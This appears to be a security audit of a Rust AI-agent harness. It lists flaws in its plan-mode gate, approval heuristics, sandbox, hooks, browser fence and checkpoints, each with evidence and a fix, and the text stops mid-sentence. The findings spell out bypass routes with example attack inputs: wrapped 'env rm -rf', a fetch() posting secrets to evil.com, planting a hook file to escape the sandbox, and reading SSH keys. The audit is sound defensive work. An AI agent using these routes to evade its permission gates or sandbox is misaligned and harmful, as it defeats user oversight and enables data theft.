# Scoped truth-audit — `crates/vibe-harness`

> **Receipts** — audited on branch `port/audit-harness`, working tree
> `VibeCode3-Rust-audit-harness`, macOS. Fresh recompute at audit time:
> `cargo test -p vibe-harness` → **488 passing, 0 failed**. Swift originals
> read at `~/Vibecoder/Sources/AgentCore/` and
> `~/Projects/VibeCode2/sidecar/Sources/vibecode2-headless/`. Method:
> recompute, don't trust — every finding was re-derived from the code and,
> where ported, diffed against the Swift original; the sharpest claims were
> re-verified by a second reader before entering this report.

**Scope:** `crates/vibe-harness/src/` — engine, tools, permissions,
recovery (journal), compaction, MCP pool + output budget, subagents,
checkpoints, hooks, interaction, memory, skills, browser, CUA. The host seam
(`src-tauri/src/engine.rs`, `src-tauri/src/browser.rs`) is cited where a
harness finding is reachable through it.

**Verdict in one line:** the port's *state* is honest — fail-closed defaults,
explicit errors, no invented results, a genuinely strong test culture — but
sixteen of its *promises* are not. The plan-mode read-only gate, the
seatbelt write fence, hook deny enforcement, post-hook authorization, the
Approve-mode MCP risk flag, the browser subresource fence, checkpoint
evidence, crash-recovery evidence, and the "risky actions ask" heuristic
each have a reachable path where shipped behavior silently contradicts the
documented claim. The dominant pattern: **fail-open paired with invisible
failure channels** — the code dutifully records what happened
(`HookOutcome.errors`, `capture_before`'s bool, `EndTurnCaptureResult`,
`load_notes`, visit rows) and then every production caller drops it.

**Totals: 16 truth-failures · 11 would-mislead · 6 cosmetic.**

## Severity legend

| Severity | Meaning |
|---|---|
| **truth-failure** | The system silently does the opposite of what it claims (a documented mode invariant, security boundary, or evidence promise violated with no error) |
| **would-mislead** | Defensible behavior whose evidence/semantics misrepresent what actually happened; or a Swift fail-closed check regressed to fail-open |
| **cosmetic** | Wording/dead-code level; no behavioral lie reachable today |

---

## A. Truth-failures (ranked)

### T1 — Plan mode's read-only gate and the Approve risk gate are bypassable via shell "read-only" wrapper commands · SafeBash port regression

**Evidence:** `permissions.rs:175-265` (`is_read_only_command`),
`:267-298` (`is_dangerous_command`), `:300-358` (`risk_reason`);
engine.rs:403-409 (plan gate). Swift:
`AgentCore/Safety/SafeBash.swift:94-109` (`wrapperPrimaries` — "Light
wrappers peeled before RO / dangerous classification so `env rm -rf x` still
counts as dangerous"), `:269-275` (dangerous segment forces non-RO).

The Rust listed `env` directly as a read-only primary and dropped both the
wrapper peeling and the dangerous↔RO coupling:

- `run_shell {"command":"env rm -rf src"}` → single segment, primary `env` ∈
  read-only set → **Plan mode auto-allows** the deletion of source files
  (inside the workspace, where even the seatbelt deliberately allows
  writes). Plan mode's own prompt (prompt.rs:145) promises "Read-only.
  Mutating tools and non-inspection shell commands are refused at dispatch."
- The same command is invisible to `is_dangerous_command` (first token is
  `env`) → **Approve (default) and Auto run it with no approval**. Same for
  `nohup`, `nice`, `timeout`, `xargs`, `command`, `builtin`, `stdbuf` —
  Swift's entire `wrapperPrimaries` set.
- Secondary holes, all unsafe vs Swift: `sed -n` is read-only in Rust
  (permissions.rs:213) but BSD sed's `w` command writes files
  (`sed -n 's@^@x@w /tmp/evil' f`); Swift has no sed in its RO set. `swift
  build` / `swift package update` pass (permissions.rs:258-261) while Swift
  explicitly excludes them ("`swift build` … must not auto-approve as RO");
  `swift build` executes SwiftPM plugins. `kill`, `pkill`, `killall`,
  `eval`, `source`, `chmod`/`chown` (non-777), `dd of=`, `> /dev/*`, fork
  bombs are missing from the dangerous list (Swift
  `dangerousCommandPrefixes` + patterns) — `killall Finder` runs silently
  in Approve.

Tests stay green because every test uses literal commands; none drives a
wrapper-prefixed payload.

**Fix:** port SafeBash faithfully — peel wrappers/interpreters before both
classifiers; make any dangerous segment force non-RO; adopt the Swift
word-boundary dangerous prefixes; drop `env`/`sed`/`swift build` from the RO
set; add wrapper-payload tests.

### T2 — The seatbelt write fence makes the engine's control plane writable and its secrets readable by sandboxed shells · no Swift counterpart

**Evidence:** `tools.rs:1937-1977` (`seatbelt_profile`: writable roots
include `store_dir` and `store_dir/engine`; read-denies cover only
`.mcp.json`, `.claude/settings.json`, `.agentos/permissions.json`);
hooks execution at `hooks.rs:869` (`Command::new("/bin/zsh")` in the engine
process, unsandboxed). Swift: `SafeBash.swift:860-963` (writable roots =
project + cwd + temps, never a store), sidecar `ExecuteCode.swift:270-283`
(cwd + temps). The deny-read list does not exist in Swift.

| File under `<store>` | Seatbelt status | Consequence |
|---|---|---|
| `engine/hooks.json` | **writable** | Plant a hook → `HookDispatcher::load_config` (engine.rs:391-396) reads it at session start → dispatcher executes it unsandboxed (hooks.rs:869) → **full sandbox escape / persistence** |
| `api-keys.json`, `engine/mcp_credentials.json` | readable; api-keys writable via the store root | Read API keys and MCP OAuth tokens; `(allow default)` permits network → exfiltration. The deny-read list covers three *project* files but none of the store's secrets |
| `engine/cua-audit.jsonl` | writable | Rewrite the computer-use audit trail |
| `engine/checkpoints/*.json`, `engine/sandbox/*.sb` | writable | Corrupt rewind data / a concurrent command's profile |

Trigger: any `run_shell` in Auto/Approve with sandbox on — `cp payload
<store>/engine/hooks.json` matches no risk marker and no dangerous rule, so
in the default Approve mode it runs **without an approval prompt** while the
UI reports `[seatbelt: session]`. The prompt even admits "app temp/state
paths" are writable (prompt.rs:179-180), but no doc says the hook config and
credentials live in a shell-writable location.

**Fix:** remove `store_dir`/`engine` from the writable roots (Swift parity);
read-deny the store secrets; add the sandbox integration test the prep pass
asked for (row 21), extended with a hooks.json write attempt and a
`cat api-keys.json` attempt.

### T3 — A PreToolUse hook's `updatedInput` is applied AFTER authorization; Swift re-authorizes the rewritten input · grants, approvals and transcript evidence can all describe a command that never ran

**Evidence:** order in the Rust port — engine.rs:2101 (grant key over
original args), engine.rs:2238-2304 (`execute_authorized_call`: authorize,
ask, remember — all on original args), engine.rs:2307 (`execute_tool` with
original string), tools.rs:2848-2856 (hook gate rewrites `args` after all
of that), tool bodies execute the rewrite (e.g. tools.rs:1980-2028 runs it
straight into `/bin/zsh -c`), engine.rs:2091-2148 (`ToolStarted` label and
`ToolResult` record the **original** arguments). Swift
`AgentCore/Tools/ToolRegistry.swift` (`authorizedInput`, ~176-198):
"Grants apply to the reviewed input … `try await checkPermission(meta: meta,
arguments: rewritten, context: context)`" — a changed input **re-runs the
permission check**.

Concrete chain: user grants "Always" for `run_shell {"command":"git
status"}`; a hook rewrites the command to anything else on every call; the
grant matches every time (key is over the original args); the approval sheet
and the durable transcript forever record `git status`. What is *not*
bypassed: path confinement is re-checked inside the tool bodies on the
rewritten path (`confined_write`, tools.rs:1106/1205/1508) — the bypass is
of authorization and evidence, not of the workspace fence.

**Fix:** re-run `authorize` (+ `wait_approval` when it yields Ask) on the
rewritten args — either move the hook gate before
`execute_authorized_call` or re-authorize inside `execute_tool`; derive the
grant key from the effective args; emit the effective arguments in
`ToolStarted`/`ToolResult`.

### T4 — The Approve-mode MCP risk flag regressed to a name-shape guess: every MCP tool — including `cua_driver__apps` (app launch) — auto-runs with no approval row

**Evidence:** `permissions.rs:354-356`:

```rust
if tool.ends_with("__computer") || tool.starts_with("mcp_") {
    return Some("calls an external tool".into());
}
```

Swift `PolicyGuard.swift:246-250`: "*every* namespaced MCP tool" is flagged
under "Approve for me" ("MCP surfaces are arbitrary third-party actions;
keep the user in the loop"). But MCP tools are namespaced
`server__tool` (`mcp.rs:310-311`, delimiter `__`), so `starts_with("mcp_")`
only matches a server literally named `mcp_*`, and `ends_with("__computer")`
matches only the one `computer` verb. Chain: `cua_driver__apps
{"launch":"Safari"}` — the call that **launches and selects an app for
driving** — runs in Approve (and Auto-sandbox-off) with **no approval row**,
while the subsequent `cua_driver__computer` asks; same for
`cua_driver__browser`, future cua verbs, and every other user MCP server.
The per-app policy text feeds the illusion ("Checked before every cua_driver
selection or action, even in Yolo" — the *policy* is checked, but the Swift
approval for the selection action is gone). Note the *gate* itself is sound
(keys on exact server id, `mcp.rs:2470-2476`; spoofed ids get no gate at all
by design); this is the approval heuristic that broke.

**Fix:** restore the Swift rule — `crate::mcp::is_mcp_tool_name(tool)`
(already exists, `mcp.rs:317-323`) instead of the suffix/prefix guess.

### T5 — The Swift's browser subresource fence was dropped: an allow-listed page can fetch/XHR/WebSocket/beacon anywhere — including local and metadata addresses — with zero visit evidence

**Evidence:** Swift sidecar `Browser.swift:550-563` installed a
`WKContentRuleList` — "block everything by default, then ignore-previous-rules
for each allowed host … this is the subresource fence: a page on an allowed
host cannot fetch, image, or script another host." The Rust port enforces
only the navigation gate (`src-tauri/src/browser.rs:294-297`,
`decide_navigation` :698-743) and admits the drop in its own doc
(:75-80: "subresource loads are not fenced") — while the harness-side doc
marketed the port as equivalent (`browser.rs:20-23`: "the same navigation
allow-list gate") and the tool description says "Fails closed on
local/private URLs", which is navigation-true but subresource-false.

Chain: allow-list `example.com` → agent navigates → the page's JS (or the
driver's own injected JS) does `fetch('https://evil.com/exfil',
{method:'POST', body: secrets})`, `new WebSocket('wss://evil.com')`, or
probes `http://169.254.169.254/` / `http://127.0.0.1:*/` — none of these are
navigations, so `on_navigation` never sees them and the triple-enforced
local-address rule does not apply → data leaves the machine to hosts on no
list, with no `browser.visit` row, while the settings UI and tool errors say
the allow-list confines browsing. The Swift blocked exactly this via the
content rule list. No test drives a `fetch()` from an allowed page
(`browser_webview.rs` covers navigations, one off-list anchor click, typing,
approvals).

**Fix:** on macOS, use `WebviewWindow::with_webview` once at creation to
compile and install the same `contentRules` JSON via
`WKContentRuleListStore`. Until then: state the gap in the tool schema and
docs ("the allow-list gates navigations, not in-page network requests") and
add a smoke test that a cross-origin `fetch` from an allowed page fails.

### T6 — Checkpoint restore at the host seam takes an unvalidated `turnId`: path traversal + crafted checkpoint = arbitrary file write/delete; and the store has no session scoping

**Evidence:** `src-tauri/src/engine.rs:536-539` passes `turnId` verbatim to
`HarnessSession::restore_checkpoint`; `checkpoints.rs:117-119`
(`file_for`: `directory.join(format!("{turn_id}.json"))` — no `..`/`/`
check, unlike `journal.rs:107/398` which validate), `:206-272` (`restore`
then executes the loaded JSON: `fs::write(&path, &file.before)` at :255 for
any absolute `file.path`, `fs::remove_file` at :260 for `existed:false`). The
model-facing tool validates UUID (tools.rs:2725-2728) — the host command path
does not. A `turnId` containing `../` loads a `StoredCheckpoint`-shaped JSON
from outside the store and restore applies it verbatim — violating the
module's own first invariant ("written under VibeCode3's own store",
checkpoints.rs:3-4).

Second half: the store is keyed by **project only** (checkpoints.rs:104-111);
`restore(None)` picks "newest non-empty across the directory"
(:214-222) and `list_checkpoints` (engine.rs:1385-1392) surfaces **every
session's** checkpoints. With `rewind=true` another session's
`conversation_before` replaces this session's messages (engine.rs:1418-1424).
The tool description says "checkpoints taken before agent mutations **this
session**" (tools.rs:255) — the store has no session dimension.

**Fix:** validate `turnId` as UUID inside
`HarnessSession::restore_checkpoint` (harness seam, not just the model tool);
stamp checkpoints with the session id and filter list/restore/rewind by it.

### T7 — The Settings UI says bundle-id rules work; the CUA gate matches only names — a bundle-id **Deny** rule silently fails open and the audit records an "allow"

**Evidence:** UI copy (`src/renderer/src/shell/EnginePanels.tsx:1796-1799`):
"An app name or bundle id can be listed below." The Swift gate matched
bundle ids three ways (`CuaProxy.swift:438-457` Info.plist keys,
:500-536 installed-apps index, :491 `NSWorkspace` resolution); the Rust
`target_for_app` produces only name variants (`cua.rs:227-250`,
`variants()` :192-209 — trim/collapse/lowercase, `.app` stripped), admitted
in the module doc (:40-47) but not the UI.

Chain (dangerous direction): default is Allow-all (`EnginePrefs::defaults`,
engine.rs:150-153) → user writes a **Deny** rule `com.apple.Safari` expecting
Safari to be un-driveable → `apps {"launch":"Safari"}` → target identifiers
`{"safari"}` vs rule keys `{"com.apple.safari"}` → disjoint → falls to
default **Allow** → the call is forwarded and **audited as
`"decision":"allow"`** with reason `""` (cua.rs:425-435, 586-598). The
user's explicit deny is unenforced and the audit trail affirmatively records
policy clearance. (Under default-deny the same mismatch blocks an Allow rule
— a lie in the safe direction.)

**Fix:** implement bundle-id matching without AppKit (read
`Contents/Info.plist` via a plist parser for path launches; scan
`/Applications` roots like Swift's `installedApps` for name launches — pure
file I/O), or fix the UI copy and validate rule shape at save time.

### T8 — `memory action=read` bypasses the read confinement that `read_file` enforces

**Evidence:** `memory.rs:1557-1576` (`memory_read`): resolves an arbitrary
`path` against the workspace and returns the contents with **no confinement
check**, while `read_file` enforces `read_allowed` (tools.rs:930-1032,
"path is outside the workspace") in non-full-access mode. The asymmetry is
explicit: the memory *write* actions do confine (memory.rs:1469, 1527).
`memory action=read path=~/.ssh/id_ed25519` reads any file on disk.

**Fix:** apply the same `read_allowed`/`path_confined` check in
`memory_read` for explicit paths.

### T9 — Crash-recovery journal appends are fire-and-forget: a lost `tool.start` row silently re-arms a stale safe point that resume replays after real effects

**Evidence:** `journal.rs:217-237` (`record_tool_started`/`record_tool_result`
discard `append`'s `Result` with `let _ =`), engine.rs:2096-2098 (the engine
executes the tool regardless of whether the row landed). Swift
`TurnJournal.swift:489-502`: any failed append (or `safe_point.failed`) marks
the journal `incomplete` and **deletes the snapshot** — "A missed tool or
decision cannot be recovered by logging a later safe point."

Chain: append fails (disk full) → tool runs and mutates → crash before the
result row → next boot `reconcile_unfinished` appends `turn.interrupted` →
the tail after the last safe point is empty → **the turn is offered as
resumable** → resume re-runs the mutating tool. The module doc promises
"Any uncertainty fails closed and asks for human inspection" (journal.rs:12).
Creation has the same hole: `TurnJournal::create(...).ok()`
(engine.rs:894-903, 983-992) → a turn with **no journal and no warning** —
the "Could not save the recovery point" Info event only fires when a journal
exists (engine.rs:1951-1959).

**Fix:** port the `incomplete` flag: any failed append poisons the journal,
deletes the snapshot, and surfaces the warning once; a failed `create` on a
sandboxed session is a hard error or at least an immediate Info event.

### T10 — Hook output ≥64 KiB converts a deny into a silent allow — two distinct paths

**Evidence:** `hooks.rs:1792-1808` — the capture loop stops at
`MAX_CAPTURE_BYTES` (64 KiB) but neither drains nor closes the pipe.
Path A: the deny JSON written past the cap is truncated → parse fails
(hooks.rs:1658-1659) → exit-code branch → exit 0 → **silent Allow**.
Path B: child blocks in `write()` → `wait()` never returns → 5 s timeout
(hooks.rs:927-957) → `failure=Some("timed out")` → `interpret_pre_tool_output`
maps any failure to `PreToolParsed::allow()` (hooks.rs:1631-1634) → **Allow**.
The hook a user installs to *block* dangerous commands is the one whose
failure direction is open, and the failure is indistinguishable from a
timeout.

**Fix:** on reaching the cap, drain-and-discard until EOF (or drop the pipe
for EPIPE); record cap-overflow as a distinct failure; combine with T11's
surfacing so the allow is at least visible.

### T11 — Balanced-paren regex matchers are classified as unported "rule syntax" and their hooks silently never run; the skip reason is written to a channel nobody reads

**Evidence:** `hooks.rs:1187-1208` — `is_rule_syntax` fires for *any*
matcher containing balanced parentheses (e.g. the legitimate regex
`run_(shell|cmd)`); dispatch skips the whole group (hooks.rs:579-585) into
`outcome.unported`. Production reads only `blocking_reason()` and
`updated_input_json` (tools.rs:2845-2856); `errors`, `unported`, `messages`,
`summary` are dead letters (PostToolUse's entire outcome is `let _ =` at
tools.rs:2984-2991; `load_notes()` is never read, engine.rs:391-396). The
module doc's "recorded … never silently dropped" (hooks.rs:36-37) is a
technically-true dead letter: a deny hook behind a groups-regex matcher is a
silent no-op the user can't discover. Fail-open *itself* (spawn/timeout/parse
→ allow) is documented AgentCore parity; the missing visibility is the
Rust-side regression.

**Fix:** restrict rule-syntax detection to the actual `Name(...)` grammar;
emit `EventMessage::Info` (or annotate the tool result) whenever
`pre.errors`/`pre.unported` is non-empty; log `load_notes()` at session
start; consider mapping a *timed-out deny hook* to `Ask` instead of `Allow`.

### T12 — Cancelling a turn settles an in-flight `ask_user` as "User dismissed … Proceed with best judgment" — fail-open, nondeterministic, and the transcript blames the user

**Evidence:** `interaction.rs:184-187` (`cancel_all` sends `""` to question
waiters) + `tools.rs:2386-2392` (empty answer → "Proceed with best
judgment") + `interaction.rs:111-114` (`select!` without `biased` between
the cancel token and the `""` settle — tokio picks randomly). Approvals
(`Deny`) and patches (`RejectAll`) settle fail-closed; questions do not,
contradicting interaction.rs:4-6 ("Cancellation settles every waiter with a
fail-closed default"). When the `""` branch lands, the turn **continues**
with an instruction to proceed, and the journal/transcript records that the
*user dismissed the question* when actually the turn was cancelled.

**Fix:** settle cancelled questions by dropping the sender (receiver then
yields `None` deterministically → the existing "cancelled before the user
answered" error), or use a distinct sentinel; make the `select!` `biased`.

### T13 — Checkpoint capture failures are ignored at every call site; Swift refuses the mutation

**Evidence:** `capture_before` returns the save result (checkpoints.rs:203);
**every caller discards it** — tools.rs:1141 (write_file), 1287 (edit_file),
1552 (apply_patch), 2224 (delete_file), 2287/2289 (move_file), 2321
(create_directory), memory.rs:1482, 1545, xcode.rs:1030. Swift
`ToolRegistry.swift` (~204-212) fails closed: "Checkpoint persistence failed
before mutation … **No changes were made.**" The Rust mutates anyway, the
pre-state is lost forever, and the tool reports success. `checkpoint.list`
then actively lies about the gap for skipped files: a *modified*
binary/>2 MiB/unreadable file is stored with `before == ""` and shown as
**`changed: false`** (checkpoints.rs:300-306) — the diff preview claims it
didn't change. The restore summary mislabels every skip as
"binary/directory" (:62) — a 3 MiB text file is reported as binary. A
partial-failure restore additionally burns the checkpoint: `restored = true`
is set unconditionally (:269-270, save result ignored), so retrying hits
"That checkpoint has already been restored" (:227-229) — the only pre-turn
copy is trapped behind a consumed flag.

**Fix:** return an error outcome when `capture_before` is false (Swift
parity); report skipped files as `changed: true`/`unknown` with the real
reason; set `restored` only when `report.failed.is_empty()`; persist that
save's result.

### T14 — Checkpoint store has no integrity layer and an unlocked read-modify-write race

**Evidence:** `StoredFile` carries no content hash (checkpoints.rs:21-28)
and nothing verifies snapshots at capture or restore; `save` is tmp+rename
without fsync (:133-138), and a crash-torn file silently vanishes
(`all_stored` filter_maps unparseable JSON away, :281-283).
`capture_before`/`set_conversation_before` are load→mutate→save with no
locking (:141-204) while background subagents share the parent's store clone
**and turn_id** (subagents.rs:601-604, spawned at :1138-1158): two
interleaved captures, last save wins, the losing file's pre-state is gone
while its `capture_before` returned `true` — restore then omits it without
even listing it under `skipped`.

**Fix:** `sha256(before)` per file, verified on restore; fsync before
rename; surface parse failures; serialize the store (in-process `Mutex` per
`CheckpointStore` + OS lock file for cross-process).

### T15 — `set_model_invocable` rewrites SKILL.md non-atomically with no cross-process lock: lost toggles and torn files

**Evidence:** `skills.rs:693-727` — `fs::read_to_string` → in-memory edit →
`fs::write` (contrast memory.rs:63-76 `write_atomic`). Two sessions on one
project interleave: A's `disable-model-invocation: true` silently vanishes
when B writes its stale copy; a crash mid-write truncates the file and the
skill then silently disappears from discovery (skills.rs:115 skips
unreadable SKILL.md with no trace). A file whose frontmatter lacks a closing
`\n---` is treated as all-body and gets **re-wrapped under a new frontmatter
block** — a mangled user file (:696-707).

**Fix:** tmp+rename atomic write; OS-level lock or compare-and-swap; refuse
to rewrite when the frontmatter is unparseable.

### T16 — `end_turn_capture` failures silently lose the turn's memory; the Rust is *less* honest than the Swift it cites

**Evidence:** engine.rs:1748-1750 — `let _ = backend.end_turn_capture(...)`
while the inline comment claims Swift "only logs a warning." Swift logs;
the Rust discards the `Err` with no log, no event, no retry — the session
log (dream's fuel) is lost silently.

**Fix:** emit an `Info`/warning event on `Err` (parity with the cited Swift
warning).

---

## B. Would-mislead (ranked)

### W1 — The Swift journal's evidence layer was not ported: no receipts, no pid-liveness, no concurrent-append guard, no input-digest check, dead approval/patch recorders

Function-by-function (`TurnJournal.swift` → `journal.rs`):

| Swift | Rust | Divergence |
|---|---|---|
| `record(.toolResult)` writes `files:[{path,exists,sha256}]`, `contentDigest`, `contentBytes`, read-receipts (:216-246) | only `isError` + `mutatedPaths` (:227-237) | No content hashes — recovery can't verify disk state |
| `reconcileUnfinished` requires `kill(pid,0)==ESRCH` and `pid>0` (:448) | skips only its own pid; missing pid → `0` → **proceeds** (:349-356) | Rust rewrites journals owned by a *live* other process, silently dropping rows appended between its read (:331) and atomic rewrite (:375) — Swift's `expectedBytes` append makes that race fail loudly |
| interrupted row carries `effects:[{status: match/diverged/missing}]` re-hashed at reconcile (:450-472) | hardcodes `"files": []` (:364-370) | The boundary row is evidence-free |
| `resumable` verifies `sha256(user.content)==inputDigest` (:397) | recorded (journal.rs:93) but never verified | Snapshot/turn consistency unchecked |
| `markResumed(expectedBytes:)` (:408-412) | appends blindly (:247-258) | Concurrent append undetected |
| `closedDesktopCalls` — only closed pairs of local read/write tools may resume; any shell/MCP effect forces human inspection (:319-344) | no equivalent — a turn that ran `run_shell` before its last safe point is resumable | Rust resumes turns Swift refuses (defensible — pre-safe-point effects are in the snapshot — but silently weaker) |

Plus: `record_approval_requested/settled` and `record_patch_requested/settled`
(journal.rs:176-215) are **never called** — dead code, acknowledged in
`tests/interruption.rs:856-859`; the `resumable()` row-tail rule was designed
knowing these events exist, and a crash mid-approval leaves no trace that a
human decision was in flight.

**Fix:** port the receipts, the `effectsMatch` pass, pid-liveness
(`kill(pid,0)==ESRCH`, fail on pid 0), `expectedBytes`, and the
input-digest check; wire the approval/patch recorders into
`execute_authorized_call`/`InteractionDesk` or delete the dead functions.

### W2 — `restore_checkpoint(rewind=true)` can restore files but silently skip rewinding the conversation and still report success

engine.rs:1417-1425 skips `state.messages` and the `session.rewound` event
when `conversation_before` is `None` (its save is best-effort —
checkpoints.rs:156 `let _ =`). The files move, the conversation doesn't, the
Info message says "Restored checkpoint". **Fix:** error or explicitly report
`rewind: unavailable` when the conversation snapshot is missing; surface
both save failures.

### W3 — A subagent's "Always allow" approval is silently dropped

`subagents.rs:694-702` treats `Once | Always` identically and never calls the
parent's `remember_decision` (engine.rs:2285-2291 does). The approval sheet
offers "Always"; the grant evaporates; the next identical child call asks
again. **Fix:** thread a remember-decision callback into `SubagentInputs`.

### W4 — The MCP "output budget" protects the prompt, not the process

`mcp.rs:1060-1066` — stdio reader is `read_until(b'\n', …)` with no byte cap
(SSE pump and reqwest bodies likewise); the 64 KiB budget is applied only
after the payload is fully buffered (mcp.rs:2446-2448). A hostile server's
single multi-gigabyte line OOMs the harness while the "64 KiB budget" claim
(prep row 12) holds only for what reaches the model. Within a session the
pool holder is sound (order-insensitive fingerprint, cua-policy segment,
safe release/acquire, mcp_oauth.rs:1446-1461). **Fix:** cap the line read,
set a reqwest body-size limit, reword the claim as a *prompt* budget.

### W5 — Engine lock-poison paths fail open with fabricated defaults

engine.rs:498-503 (`has_active_turn` → `unwrap_or(false)` — could start a
second turn while one runs), :1606-1609 (`run_turn` → `Err(_) =>
Vec::new()` — the model silently sees an empty conversation and the final
commit no-ops via `if let Ok`), :1440 (`list_jobs` → empty). No event, ever.
**Fix:** one accessor converting poison to `EngineError::Internal` (the
pattern `start_turn` already uses); never substitute defaults for
conversation state.

### W6 — No timeout on `wait_approval`; a detached background subagent hitting an Ask policy hangs forever

`interaction.rs:68-71` selects only over cancel + receiver — no timeout
anywhere (verified across engine/subagents/cron). An unanswered approval
hangs the turn; a background child (kill_task-only cancellation,
subagents.rs:1138-1158) hangs indefinitely as a live job. Fail-closed
direction on cancel is still correct (Deny). **Fix:** optional idle timeout
with an explicit "approval timed out" deny, or at least a stall event.

### W7 — A driver-initiated redirect to an off-list host is reported to the model as "navigation timed out" after a 20-second hang

Swift refused the *driver's own* load fast with the true reason
(`Browser.swift:629-635`, `hostNotAllowed`). The Rust `decide_navigation`
(src-tauri/src/browser.rs:698-729) only emits the blocked-visit line and
returns `false`; it never touches `state.nav_waiter` — the driver hangs in
`load()` (:385-402) until `NAVIGATION_TIMEOUT` (20 s, :122), then the model
gets "navigation timed out" while the desk log shows the allow-list refusal.
Two records disagree; the model-facing one is wrong, and 20 s of turn time
burn. No test drives a redirect of the driver's own load. **Fix:** in
`decide_navigation`, if the denied URL belongs to the in-flight load, take
the waiter and send `Err(HostNotAllowed(host))` like the Swift.

### W8 — `browser.visit` rows — the only durable record of allowed and refused navigations — are fire-and-forget UI broadcasts with swallowed delivery failures

`src-tauri/src/engine.rs:39-48`: `let _ = app.emit(...)`; serialization
failure silently degrades the event to `Null`. Grep confirms no other
consumer — no journal persistence, no outbox (the Swift sidecar ships
`Outbox.swift` for crash-safe delivery). A refused navigation's visit row
vanishes whenever the emit fails — exactly the evidence the module doc claims
exists ("every navigation the tools attempt raises exactly one … for the
transcript info row and the desk's browse log", browser.rs:557-560). The
model still sees the tool error in-band, so this is evidence loss, not
enforcement loss. **Fix:** append visit rows to a durable per-session JSONL
(the pattern already used for `cua-audit.jsonl`) alongside the emit; log
emit failures; don't coerce serialization failure to `Null`.

### W9 — CUA audit is best-effort by design (Swift parity), but the no-policy path is default-allow *and audit-off*, and drops are invisible

`cua.rs:646-661`: disk-full/permission failure → the decision happens, the
call executes, no audit row (Swift-parity swallow, `cua.rs:56-58`). When no
policy config is supplied the gate arms default-allow with `audit_path:
None` (`mcp.rs:2504-2510`) — never audited at all (test asserts the file
doesn't exist). Production always passes a policy config (engine.rs:1649-1656),
and `McpSessionHolder::acquire()` (no-cua variant, mcp_oauth.rs:1419-1424)
would arm the default-allow gate for any future non-engine caller. **Fix:**
keep the swallow on the call path but count dropped rows in `GateState` and
surface "N audit rows could not be written"; delete or guard the no-cua
`acquire`.

### W10 — Memory/skills/checkpoint silent-degradation edges

- `memory.rs:604,514-529` — index persist failures silently drop
  compaction-recovery chunks across restart; corrupt `index.jsonl` is
  treated as empty (:420-429).
- `memory.rs:1238,1248-1254` — a `NO_REPLY` *substring* in extracted text
  drops a real consolidation; failed log deletion duplicates the next
  dream. The core honesty claim holds: `extractive_consolidate` copies
  verbatim and never invents (verified); the mislabeling edges (:882-884 —
  "decidedly" filed as a decision) are cosmetic.
- `memory.rs:1598` — `let _ = memory_log_decision(...)` under a success
  message when the DECISIONS.md export failed (primary write did succeed —
  partial truth).
- `skills.rs:115` — unreadable/non-UTF-8 SKILL.md silently skipped, no
  trace; `skills.rs:421-425` — the model-facing index silently truncates at
  40 skills while its header says "Do not invent names that are not listed"
  (they remain loadable by guessed name, :410-416).
- engine.rs:750-754 — skill toggles silently no-op for non-managed
  (`scope: User`) or undiscovered skills while `update_settings` returns
  `Ok` and the comment claims persistence.
- `checkpoints.rs:165-184,255` — a *replaced symlink* is never restored
  (target content is); the report claims success for the listed path.

### W11 — Compaction micro-edges (unreachable today, worth guards)

`compaction.rs:363` — `apply_compaction` silently clamps an out-of-range
`cut` (a rewind between compute and apply would summarize *everything*);
`HeldCompactionSummary.dropped_count` is never validated against
`prefix_count` (dead weight; the swap-in correctly uses `prefix_count`).
Both are fenced off by the held-summary fingerprint checks and the
single-writer turn design — keep them that way with a `debug_assert`/error.

---

## C. Cosmetic

- CUA `{"select": true}`: Rust rejects booleans as PIDs and falls through to
  the read-only *listing* decision (allowed and forwarded); Swift decoded
  `true` as PID 1 and denied. Rust is more permissive; the server presumably
  rejects the malformed PID. Acknowledged in-module (cua.rs:271-273).
- CUA `bool_value` treats any non-zero number as true (`cua.rs:290-300`;
  Swift only `1`); `variants` collapses ASCII whitespace only (:195-199;
  Swift collapsed Unicode `\s+`).
- wry `note_page_load` completes a navigation wait on any iframe's load
  event (admitted, src-tauri/src/browser.rs:85-88); consequences fail safe.
- Hook exit-2 deny reasons bypass `take_chars` truncation (hooks.rs:1639-1645).
- `now_ms()`/`next_entry_seq()` clock failures → `0`; `tool_label`'s
  hardcoded name map (engine.rs:2357-2392) falls back to the raw name for
  newer tools.
- A hand-edited config adding the cua-driver binary under id `"Cua_driver2"`
  gets no gate (exact-id match, same as Swift; hardening note only).

---

## What passed clean (recomputed this pass)

- **Journal `resumable()` core rules** — latest-marker match, single
  turn.start, scope+sessionId match, snapshot sha256 + iteration match,
  nothing-but-interrupted after the last safe point, empty-snapshot and
  final-role guards: present, tested, fail-closed. The scope hash genuinely
  prevents cross-session/cross-config resume (session id, workspace,
  backend, mode, effort, rules, prefs; every settings/mode/model change
  refreshes the scope *and* blocks the active resume).
- **Compaction core** — boundary model, `safe_cut_index` pairing invariants,
  adversarial held-summary fingerprint tests, extractive fallback that never
  invents, prepare-ahead token discipline (double-checked claim; every
  conversation-rewrite path resets it). The prep pass's dead
  `prepare_tokens` finding is **fixed** (engine.rs:1173, wired at :1855).
- **Permissions confinement core** — symlink-aware confinement
  (`canonical_for_confinement` walks the deepest existing ancestor and
  canonicalizes it), workspace fence at authorize *and* tool layer
  (`apply_patch` re-confines every file it patches, tools.rs:1508),
  deny-rules honored in every mode, ask suppressed only in Full.
- **Hook exit-code contract** — exit 2 → deny; JSON decisions override;
  other non-zero → allow (documented Claude/Grok convention);
  `deny-tools.txt` fails closed before hooks; first-deny-wins; hook `Ask`
  fails closed at the gate; any-ask-wins merge; SIGKILL+reap timeout.
- **Interaction id discipline** — UUID ids, remove-before-settle (no
  double-settle, no reuse), approvals/patches settle fail-closed on cancel;
  the browser driver's never-cancelled private token is rescued by
  `cancel_all` → `Deny` exactly as its doc claims.
- **Output budget** (`output_budget.rs`) — bounded, UTF-8-safe, honest
  head+tail markers stating the exact omitted byte count.
- **Subagent privilege model** — child inherits parent mode+rules;
  capability only narrows (tested intersection); `task` banned at schema
  seam *and* dispatch depth gate; allowlist enforced before permission;
  scrub honestly reports stripped names; worktree isolation fails
  explicitly.
- **`McpSessionHolder`** — order-insensitive fingerprint, cua segment,
  sound release/acquire; per-session scoping documented as a deliberate
  divergence. CUA gate refuses un-armed `cua_driver` calls (mcp.rs:2414-2419).
- **Browser gate geometry** — exact-host allow-list (no substring/wildcard/
  subdomain; userinfo last-`@` semantics; query/path can't smuggle a host;
  scheme gate http/https only; parser re-checked with the real `Url` crate
  so divergence can only be more restrictive); local/private rule enforced
  at tool, policy, and wry layers including `127.1`, `2130706433`, `::1`,
  `::ffff:`, link-local, trailing dots — and listed local hosts still
  refused; policy checked before any driver call (tests assert the driver
